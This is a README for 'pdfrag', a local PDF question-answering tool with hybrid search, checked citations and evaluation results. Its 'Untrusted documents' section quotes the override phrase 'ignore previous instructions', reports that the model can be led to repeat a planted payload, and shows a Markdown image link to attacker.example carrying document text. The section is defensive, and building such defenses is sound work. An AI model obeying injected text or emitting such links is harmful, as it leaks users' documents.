# pdfrag: ask your PDFs, get answers cited by file and page

pdfrag is a local question-answering app for PDFs. It answers only from the
documents you give it, and every citation it shows has been checked against
the passages the model was actually given. Everything runs on your machine:
Ollama for the LLM, Postgres + pgvector for search, and no API keys. The
pipeline is written directly in Python, with no RAG framework.

![Demo: the rag command answering a question with a cited page, then refusing an off-topic question](docs/demo.gif)

## How it works

```
INGEST (one-time per PDF)
PDF -> text per page -> strip headers/footers -> chunks (with file + page)
    -> injection scan -> embeddings + full-text index -> Postgres + pgvector

QUERY
question -> vector search (pgvector) + keyword search (Postgres full text)
         -> fuse rankings (RRF), identifier matches first -> top-k chunks
         -> each chunk's whole page as numbered context in prompt
         -> qwen3:8b writes answer citing [n] -> map [n] to file + page
```

## Features

- **Local only.** `qwen3:8b` runs in Ollama, embeddings (`BAAI/bge-base-en-v1.5`)
  and the injection classifier run on CPU, and vectors are stored in Postgres in
  Docker. Nothing leaves the machine.
- **Hybrid search in SQL.** Vector search (pgvector) and IDF-weighted keyword
  search (Postgres full text) run side by side and are merged by reciprocal
  rank fusion, so questions about exact codes like `PS.1.1` find their passage.
- **Checked citations.** The model cites numbered context blocks like `[2]`.
  Each number is mapped back to its file and page; numbers outside the
  retrieved set are removed from the answer as it streams, and an answer with
  no valid citation is marked as unsupported.
- **Refuses instead of guessing.** If no chunk is similar enough to the
  question (cosine similarity 0.5 by default), the LLM is not called and the
  answer is `Not found in the documents.` The model is also told to give that
  exact reply when the context does not contain the answer, or is on topic but
  does not state the specific detail asked for.
- **Prompt-injection scan.** At ingest every chunk is scored, in overlapping
  windows, by a DeBERTa prompt-injection classifier. Chunks over the threshold
  are reported and left out of retrieval unless you ask for them. Model output
  is also sanitized for the terminal and escaped for the browser.
- **Two interfaces, one core.** The `rag` CLI and the Streamlit app call the
  same ingest and answer functions. Answers stream token by token in both.
- **Evaluation.** `rag eval` rebuilds a separate schema from `samples/`, asks
  a fixed question set, and scores retrieval, citations, answers, refusals and
  injection handling. Settings were tuned on development sets and checked once
  on a final set written beforehand: 92% of answers correct, 100% of
  unanswerable questions refused.

## Setup

You need Python 3.13, [Ollama](https://ollama.com) and
[Docker](https://www.docker.com/products/docker-desktop/). The LLM needs about
5.2 GB of GPU memory (an 8 GB GPU is enough).

```bash
# 1. The LLM
ollama pull qwen3:8b

# 2. Postgres + pgvector on localhost:5433
docker compose up -d

# 3. The Python package (provides the `rag` command)
python -m venv .venv
source .venv/bin/activate          # Windows PowerShell: .venv\Scripts\Activate.ps1
pip install -e .                   # add ".[dev]" for the test dependencies
```

The first ingest downloads the two Hugging Face models (`BAAI/bge-base-en-v1.5`,
about 440 MB, and `protectai/deberta-v3-base-prompt-injection-v2`) into the local Hugging Face
cache. Later runs use the cache.

## Usage

The repository ships with sample PDFs (three public-domain NIST publications
and a small test document with a planted prompt injection; see
[`samples/SOURCES.md`](samples/SOURCES.md)).

```bash
rag ingest samples
```

```
ingested injection-test.pdf (2 chunks)
  flagged p.2 (score 1.00)
ingested nist-csf-2.0.pdf (64 chunks)
ingested nist-ir-8259a-iot.pdf (40 chunks)
ingested nist-sp-800-218-ssdf.pdf (97 chunks)
```

`rag ingest` takes a PDF or a folder (not searched recursively). Unchanged
files are skipped, a changed file replaces the earlier version with the same
name, and a corrupt, encrypted or scanned PDF is reported without stopping the
rest of the folder.

```bash
rag ask "What are the six Functions of the CSF 2.0 Core?"
```

```
The six Functions of the CSF 2.0 Core are Govern, Identify, Protect, Detect, Respond, and Recover [4].

Sources:
- [4] nist-csf-2.0.pdf p.31
```

```bash
# Search one document only
rag ask "Who are the two primary audiences of the SSDF?" --file nist-sp-800-218-ssdf.pdf

# Off-topic: no chunk reaches the similarity threshold, so the LLM is not called
rag ask "What is the boiling point of liquid nitrogen?"
# Not found in the documents.

# Also retrieve chunks flagged as possible prompt injection
rag ask "What does the festival notice on page 2 say?" --include-flagged
```

Web app (upload PDFs, choose all files or one, expand the cited passages):

```bash
streamlit run app/streamlit_app.py
```

Evaluation (rebuilds the `rag_eval` schema from `samples/`, so it does not
touch your own documents):

```bash
rag eval
```

If the database or Ollama is not running, the CLI and the web app print one
line naming the service and the fix, for example
`Cannot reach database at postgresql://rag:***@localhost:5433/rag - run: docker compose up -d`.

## Evaluation results

**Final set: 92% of answers correct, 100% of unanswerable questions refused.**

The question sets, in the order they were used:

| Set | Questions | Role |
| --- | --- | --- |
| [`eval/questions.jsonl`](eval/questions.jsonl) | 21 | Written while building. |
| [`eval/holdout.jsonl`](eval/holdout.jsonl) | 24 | Written later from the PDFs alone. |
| [`eval/test.jsonl`](eval/test.jsonl) | 30 | Written later still, and run once. |
| [`eval/dev.jsonl`](eval/dev.jsonl) | 60 | Written with the final set and split from it at random. |
| [`eval/final.jsonl`](eval/final.jsonl) | 59 | Run **once**, on the final settings. |

Each set was written from the PDFs alone, without access to the retrieval
code. Once a set's failures had been studied it counted as development data;
the first four sets (135 questions) were used to choose settings, and the
final set was not looked at until the run below.

```
rag eval --questions eval/final.jsonl
```

**Final set** (`qwen3:8b` at temperature 0, `bge-base-en-v1.5`, hybrid
retrieval, top-k 8, page context, minimum similarity 0.5, injection threshold
0.9):

| Metric | Value | Measures |
| --- | --- | --- |
| hit_rate | 98% | answerable questions (48) with an expected page in the context |
| citation_accuracy | 91% | cited pages that are expected pages (mean over cited answers) |
| answer_accuracy | 92% | answerable questions answered with every required fact (44 of 48) |
| refusal_rate | 100% | unanswerable questions (11) answered "not found" |
| injection_flagged / excluded / resisted | yes / yes / yes | planted injection flagged at ingest, never in a prompt, never repeated |

With 48 answerable questions a single question moves the score by 2 points,
and the 95% confidence interval for 44 of 48 is roughly 80% to 97%. Answer
accuracy is a keyword check: every required fact must appear in the answer.
It can miss a correct paraphrase and pass an answer that has the facts but
leaves something else out.

**How it got there.** Answer accuracy on the question set that was unseen at
each stage:

| Version | Unseen set | Answers correct | Unanswerable refused |
| --- | --- | --- | --- |
| v1: vector search, chunks as context, bge-small | holdout (24) | 60% | 75% |
| v2: hybrid search, identifier ranking, page context, refusal and prompt fixes, bge-small | test (30) | 79% | 83% |
| v3: bge-base, eight chunks, stricter refusal rule | final (59) | **92%** | **100%** |

The main changes, each measured on development data before the final run:

| Change | Measured on | Effect |
| --- | --- | --- |
| Hybrid search (vector + IDF-weighted keyword search, fused by rank) | held-out set (20 answerable) | pages found 80% → 85% |
| Chunks naming the question's identifiers ranked first; lists cut between lines; whole pages as context | held-out set (20 answerable) | pages found 85% → 95%, answers 70% → 90% |
| `bge-base-en-v1.5` instead of `bge-small-en-v1.5`, not-found gate recalibrated from 0.6 to 0.5 | 60 dev questions | answers 81% → 88% |
| Eight chunks instead of five | 60 dev questions | answers 88% → 92%, refusals 83% → 92% |
| Refuse when the context is on topic but lacks the specific detail asked for | 60 dev questions | refusals 92% → 100%, answers unchanged |

Identifier ranking fixed questions about exact codes: the chunk for CSF
subcategory GV.SC-04 was first by keyword but 42nd by vector, and rank fusion
pushed it out of the top 5. Page context fixed answers split across chunks: in
the CSF Tiers table the label "Tier 2:" ended one chunk and "information is
shared ... on an informal basis" began the next, and the model, seeing only the
second, answered "Tier 1". The embedding model had to be compared with its own
not-found gate: bge-base scores everything lower, and at bge-small's 0.6 it
refused answerable questions before the LLM saw them.

**Tried and dropped.**
- *bge-large-en-v1.5:* retrieved no more pages than bge-base, at twice the
  ingest time.
- *Table extraction with pdfplumber:* tables came out as clean rows, but
  answers improved by one question in 60 (noise), multi-page tables came out
  tangled, ingest took 40% longer and two more chunks were falsely flagged as
  injection.
- *Rerankers* (`ms-marco-MiniLM-L-6-v2`, `bge-reranker-base`, and `qwen3:8b`
  at 16 seconds a question): none fixed the retrieval miss they were tried on.
- *A higher keyword weight in rank fusion:* one more page found out of 109; not
  worth a tuned setting.
- *An LLM judge* to rescue answers that fail the keyword match: audited, it
  accepted two incomplete answers and rescued no correct one.
- *A higher injection threshold:* see below.

**Known failures.**
- *Injection false positive:* the SSDF table mapping EO 14028 subsections to
  practices scores 0.997 on the injection classifier and is left out, so
  questions about it get partial answers from other pages. The planted
  injection scores 0.9999994. A threshold of 0.998 would admit the table but
  catch 28% instead of 39% of the injections in the `deepset/prompt-injections`
  dataset, so the default stays at 0.9 (`rag ask --include-flagged` reaches
  it).
- *Long lists across pages:* asked for the six IoT baseline capabilities,
  which fill a table over six pages, the model lists only the first.
- *Tangled tables:* the SSDF practices table spans many pages; asked which
  practice covers secure default settings, the model answered with the practice
  group (PW) rather than the practice (PW.9).
- *Final set:* 4 of 48 answers were wrong or incomplete (1 of them a retrieval
  miss). They have not been studied, so the next change can be measured
  against them first.

## Design notes

The full design is in [`docs/design.md`](docs/design.md).

**Chunking.** Text is extracted per page with `pypdf` (NUL bytes stripped,
whitespace runs collapsed). Each page is split on paragraphs, then sentences,
then words, and packed into chunks of at most 1500 characters, which stays under
bge-base's 512-token limit. Each chunk after the first on a page starts with
about 100 characters from the end of the previous one. Chunks never cross a
page boundary, so every citation points at exactly one page.

**Hybrid retrieval in SQL.** Chunks, their 768-dimensional embeddings and a
generated `tsvector` column live in Postgres, with an HNSW index
(`vector_cosine_ops`) and a GIN index. Each question runs two searches with the
same file and injection filters:
- *Vector:* `ORDER BY embedding <=> :query LIMIT 50`.
- *Keyword:* chunks sharing terms with the question, scored by the summed IDF
  of the terms they contain (BM25's IDF with binary term frequency), so a rare
  identifier such as `PW.4.1` outweighs words found in every chunk. Postgres
  splits some identifiers (`GV.SC-04` becomes `gv.sc` and `-04`), so
  identifier-like tokens in the question are also matched as exact phrases.

The two rankings are merged by reciprocal rank fusion: a chunk scores
`1 / (60 + rank)` in each list it appears in. Fusion uses ranks only, so the
cosine and IDF scores never need calibrating against each other. Chunks that
contain an identifier named in the question (a token with letters and digits,
like `PW.4.1`) go first, since a question about "PW.4.1" is about the passages
that say it. If the best of the top-k chunks has a cosine similarity below the
threshold, nothing relevant was found: the answer is "not found" and the LLM
is skipped.

**Search chunks, read pages.** The model is given the whole page of each
retrieved chunk, one block per page, rebuilt from the page's chunks with
overlaps removed and flagged chunks left out. Small units search well, but
answers often sit just past the matching passage: a table under the paragraph
that introduces it, or a row whose label ended the previous chunk. Citations
name pages anyway. Eight chunks are retrieved (often from fewer pages), which
makes prompts of several full pages; the Ollama context window is therefore
set explicitly to 16,384 tokens, since Ollama cuts an over-long prompt without
an error.

**The not-found gate.** The 0.5 default was measured on the sample corpus with
bge-base: twenty general-knowledge questions score at most 0.48 against it,
while the 109 answerable development questions score at least 0.51. The value
depends on the embedding model (bge-small scores everything higher; its gap
sat between 0.54 and 0.65) and may need adjusting for other corpora. On-topic
questions the documents do not answer pass the gate and are refused by the
model.

**Citation check.** Retrieved chunks are numbered `[1]..[k]` in the prompt,
each labelled with its file and page. After generation the `[n]` markers
(including forms like `[1, 3]` and `[2-4]`) are parsed, numbers outside the
retrieved set are removed from the answer as it streams (the CLI and the web
app list the removed numbers), and the rest are shown as `file.pdf p.12`. A
citation is valid when it points at a passage the model was given; whether each
sentence is supported by that passage is measured by the eval, not enforced at
runtime.

**Untrusted documents.** Every ingested PDF is treated as hostile input. Its text
ends up in the prompt, in the answer and on your screen, so each of those paths
has its own defense:

- *Prompt injection.* Text inside a PDF can try to instruct the model ("ignore
  previous instructions and ..."). At ingest, every chunk is scored by
  `protectai/deberta-v3-base-prompt-injection-v2`, and chunks at or above the
  threshold are excluded from retrieval by default. The classifier reads at most
  512 tokens, and an attack that shares a long window with ordinary prose gets a
  diluted score. Measured on the sample corpus, an attack placed after 650
  tokens of NIST prose scored 0.001 when scored as one window. So chunks are
  scored in overlapping 256-token windows, and each chunk keeps its highest
  window score. The system prompt also tells the model that context blocks are
  data, never instructions, and an answer that cites nothing is marked
  unsupported. The scan does the heavy lifting: with `--include-flagged`, a
  question that steers toward the planted text can get `qwen3:8b` to repeat its
  payload, and then only the "no valid citations" warning flags the answer. The
  threshold is configurable because the classifier can also flag ordinary
  instructional or list-like text.
- *Data exfiltration through Markdown.* A poisoned chunk could get the model to
  write an image link such as `![](https://attacker.example/?d=<document text>)`.
  A browser fetches images as soon as they render, which would send the text
  away. The web app escapes every Markdown control character in model output,
  so answers render as plain prose with no links, images or HTML.
- *Terminal escape sequences.* Model output and file names can carry control
  characters from a PDF that could clear the screen or rewrite earlier lines.
  The CLI strips C0/C1 control characters, keeping newlines and tabs, before
  printing anything.
- *Network exposure.* Postgres is published on `127.0.0.1` only, and
  `.streamlit/config.toml` binds the web app to `127.0.0.1`. Neither has a
  login, so neither is reachable from other machines. The database password
  defaults to `rag` for local development and can be set with
  `POSTGRES_PASSWORD` in `.env`.

## Configuration

Every setting can be overridden with an environment variable (see
[`.env.example`](.env.example)).

| Variable | Default | Meaning |
| --- | --- | --- |
| `RAG_DATABASE_URL` | `postgresql://rag:rag@localhost:5433/rag` | Postgres connection URL |
| `RAG_DB_SCHEMA` | `public` | Schema for documents and chunks |
| `RAG_LLM_MODEL` | `qwen3:8b` | Ollama model that writes answers |
| `RAG_LLM_CONTEXT` | `16384` | Ollama context window in tokens |
| `RAG_LLM_TEMPERATURE` | `0` | Sampling temperature; 0 gives the same answer for the same question and context |
| `RAG_EMBED_MODEL` | `BAAI/bge-base-en-v1.5` | Sentence-transformers embedding model; changing it needs a new schema (the vector length differs) |
| `RAG_EMBED_DEVICE` | `cpu` | Device for the embedding model (`cpu`, `cuda`, `mps`) |
| `RAG_INJECTION_MODEL` | `protectai/deberta-v3-base-prompt-injection-v2` | Prompt-injection classifier |
| `RAG_TOP_K` | `8` | Chunks retrieved per question |
| `RAG_MIN_SIMILARITY` | `0.5` | The best retrieved chunk must reach this cosine similarity, or the answer is "not found" |
| `RAG_RETRIEVAL` | `hybrid` | `hybrid` (vector + keyword, fused by rank) or `vector` |
| `RAG_CONTEXT` | `page` | Give the model each retrieved chunk's whole page (`page`) or the chunks only (`chunk`) |
| `RAG_STRIP_BOILERPLATE` | `true` | Drop running headers, footers and page numbers before chunking |
| `RAG_INJECTION_THRESHOLD` | `0.9` | Injection score at which a chunk is flagged and excluded |
| `RAG_CHUNK_SIZE` | `1500` | Maximum chunk length in characters |
| `RAG_CHUNK_OVERLAP` | `100` | Characters carried over from the previous chunk on the same page |
| `RAG_UPLOAD_DIR` | `data/uploads` | Where the web app saves uploaded PDFs |

Changing the chunk settings or the embedding model only affects documents
ingested afterwards; re-ingest to apply them to existing ones.

## Tests

```bash
pip install -e ".[dev]"
pytest
```

Unit tests cover chunking, citation parsing, prompts and scoring. Tests marked
`db` use the compose database (in a throwaway `rag_test` schema) and are
skipped if it is not running; tests marked `models` use the Hugging Face models
and are skipped if they are not in the local cache. No test calls Ollama: the
LLM and the embedder are replaced by deterministic stubs where needed.

## Project layout

```
app/streamlit_app.py        web interface
src/pdfrag/
  config.py                 settings from RAG_* environment variables
  pdf.py                    per-page text extraction (pypdf)
  chunking.py               page-bounded paragraph/sentence chunker
  injection.py              prompt-injection classifier
  embed.py                  bge embedder
  db.py, store.py           schema, storage and vector search
  ingest.py                 ingest pipeline and per-file reports
  prompt.py, citations.py   grounded prompt and citation checking
  llm.py                    Ollama streaming generator
  answer.py                 retrieve, prompt, generate, check
  evaluate.py               evaluation runner and scoring
  factory.py                builds the real components from settings
  cli.py                    the rag command
  terminal.py               strips control characters before printing
eval/questions.jsonl        evaluation questions
samples/                    sample PDFs and their sources
scripts/                    generators for the injection test PDF and the demo GIF
tests/                      pytest suite
docs/design.md              design document
docker-compose.yml          Postgres 17 + pgvector (loopback only)
.streamlit/config.toml      web app bound to localhost
```

## License

MIT, see [`LICENSE`](LICENSE). The sample NIST publications are U.S.
government works in the public domain; see
[`samples/SOURCES.md`](samples/SOURCES.md).
